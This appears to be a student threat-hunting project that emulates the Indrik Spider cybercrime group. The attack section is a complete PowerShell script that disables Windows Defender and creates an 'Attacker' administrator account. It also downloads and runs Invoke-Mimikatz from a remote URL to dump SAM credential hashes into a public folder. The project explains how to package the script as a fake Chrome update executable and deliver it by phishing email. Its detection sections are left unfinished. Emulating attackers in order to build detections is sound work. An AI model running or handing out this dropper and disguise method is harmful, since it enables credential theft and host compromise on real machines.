# Max Gallagher & Maxwell Berry Final Project: Threat Hunting

## **Deliverable 1: Introduce your threat actor and the specific TTPs you are looking for.  Who are they and what is their attribution and motivation.  Provide an overview of a specific incident attributed to this attacker.**

### Threat Actor: Indrik Spider

### TTPS: 

- User Execution: Malicious File

- Create Admin Account

- Service Stop

- Credential Dumping

### Background Info

Indrik Spider is a Russian cybercrime group that was first uncovered in 2014, they were most well-known for operating the Dridex Malware which is a now a well known trojan and the BitPaymer ransomware. They used Dridex to steal millions of dollars from banks and other organizations up until 2017 when the switched to using BitPaymer. Indrik Spider as a group was motivated purely by financial gain but the generally only targeted organizations instead of specific individuals.

A specific incident that has been attributed to the Indrik Spider group is a ransomware attack on Arazona Beverages in 2019 that locked them out and completely wiped a large chunk of windows computers and servers. In this attack they used Dridex which was delivered through an email attachment which allowed them to spread the ransomware throughout Arazona's network compromising a large variety of different windows devices. This attack prevent Arazona from doing business digitally for multiple days supposedly according to an insider "losing millions of dollars a day in sales". It took Arizona over 2 weeks to rebuild their network after this attack.

Source: https://techcrunch.com/2019/04/02/arizona-beverages-ransomware/

## **Deliverable 2: Create the conditions that generate the telemetry that are associated with at least three of your TTPs.  This could be logs, active processes, strange use of powershell, files, callouts to specific IPs or DNS ,hashes etc…**

-We decided that the best way to perform the TTPs that we picked out from Indrik Spider was through the use of powershell scripting, and then combining the scripts for each step into one large script which would become an executable file that would be hidden as a different program.

-originally we planned on doing it through [Empire]((https://www.kali.org/tools/powershell-empire/#:~:text=On%20the%20PowerShell%20side%2C%20Empire,in%20a%20usability%2Dfocused%20framework.)) which is how they usually went about using PowerShell scripts but we learned that it only was compatible with windows 7 
### Turning off Windows Defender

-Before we could really do anything with our scripting we wanted to make sure that there would not be anything in windows stopping us so we started by turning of windows defender.

-This was done by putting this at the top of our PowerShell script/running it before any other commands were run 

```
Set-MpPreference -DisableRealtimeMonitoring $true
```


### Script for Creating an Admin User

```
#The values used in $Username, $Password, $Fullname, and $Description are all able to be changed to whatever you need them to be and realistically full name and description are not really necessary
 
$Username = "Attacker" 
$Password = ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force
$FullName = "Hacker Man"
$Description = "I AM SCARY BOOOOOO"
$User = New-LocalUser -Name $Username -Password $Password -FullName $FullName -Description $Description
Add-LocalGroupMember -Group "Administrators" -Member $Username
```

### Script for killing the Google Chrome Process (This can be replaced with process of choice, we just used Chrome because that is what the executable is being disguised as)

```
# Get the process ID of Google Chrome
$chromeProcess = Get-Process -Name chrome
# Stop the process
Stop-Process -Id $chromeProcess.Id
```

### Script that dumps hashed user credentials to a file that is accessible by the user we just made

-There were lots of ways for us to go about finding the hashed credentials but we ended up deciding to use Mimikatz since it is what Indrik Spider most commonly used and was also accessible to us

```
#Uses Mimikatz to find the systems credentials and then it exports it to a file that that is public to all users (just in case the user you make has a hard time getting admin)
iex (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/dievus/PowerShellForPentesters/main/Tools/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -Command token::elevate | out-null
Invoke-Mimikatz -Command lsadump::sam | Out-File -FilePath C:\Users\Public\Documents\file.txt
```

### Final Culminated Script:

```

#Disables Windows Defender
Set-MpPreference -DisableRealtimeMonitoring $true

#Creates New Admin User
$Username = "Attacker"
$Password = ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force
$FullName = "Hacker Man"
$Description = "I AM SCARY BOOOOOO"
$User = New-LocalUser -Name $Username -Password $Password -FullName $FullName -Description $Description
Add-LocalGroupMember -Group "Administrators" -Member $Username

# Stops the chrome process
# Get the process ID of Google Chrome
$chromeProcess = Get-Process -Name chrome
# Stop the process
Stop-Process -Id $chromeProcess.Id

#Uses Mimikatz to find the systems credentials and then it exports it to a file that that is public to all users (just in case the user you make has a hard time getting admin)
iex (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/dievus/PowerShellForPentesters/main/Tools/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -Command token::elevate | out-null
Invoke-Mimikatz -Command lsadump::sam | Out-File -FilePath C:\Users\Public\Documents\file.txt

```

### Converting this all into an Executable and Disguising it as a Google Chrome Update

- We used a program that we found called "PS2EXE"  (Download Link: https://github.com/MScholtes/PS2EXE/blob/master/Module/Win-PS2EXE.exe)

- When you open it you are confronted with a GUI with 3 main options to fill out:

![image](https://user-images.githubusercontent.com/70865313/236074362-75b0deed-014a-4ffa-8f5d-2ea12c207694.png)

- For the source file you want to insert your powershell script in the format of a .ps1 file

- For the Target file you are going to put in the file path + name of the file you want the exe to be saved to, make sure that while naming your file you add .exe to the end or else it won't allow you to make the conversion

- Lastly for the Icon file section you should put what ever you want the icon of the file to be, in the case of this project where we wanted to replicate a chrome update we found an image of the google chrome icon and used that.

- An additional setting that is important to check off is "Require administrator rights at runtime" as our goal with this executable is to trick the victim into running it as administrator.

-Here is an example of what it should look like once filled out:

![image](https://user-images.githubusercontent.com/70865313/236074898-1e926fda-87d2-4b82-aef6-90b3beab16dc.png)

-We also decided that the best way to simulate the attacker sending the file was through a fake phishing email (gmail actually detected it as a potential phishing attack which was a relief seeing how obvious we made it.)

![image](https://user-images.githubusercontent.com/70865313/236075651-0a42942d-42f2-440b-ace6-b50d859b051a.png)



## **Deliverable 3: Use your chosen detection tools to identify the host, process, file or activity that flags activity by your chosen threat actor.  Dashboards in wazuh or your selected SIEM are encouraged, alternatively, canned queries with your conditions are fine too.**

### Wazuh Configuration
-Once you have successfully installed Wazuh onto your system you want to use the Username and Password that it provides to login to your Wazuh portal. Once inside you will see a photo similar to the one below.


## **Deliverable 4: Your demonstration should briefly cover the documentation you've written that documents any client modifications (example, enabling powershell logging), agent deployment and configuration, server monitoring configuration.**

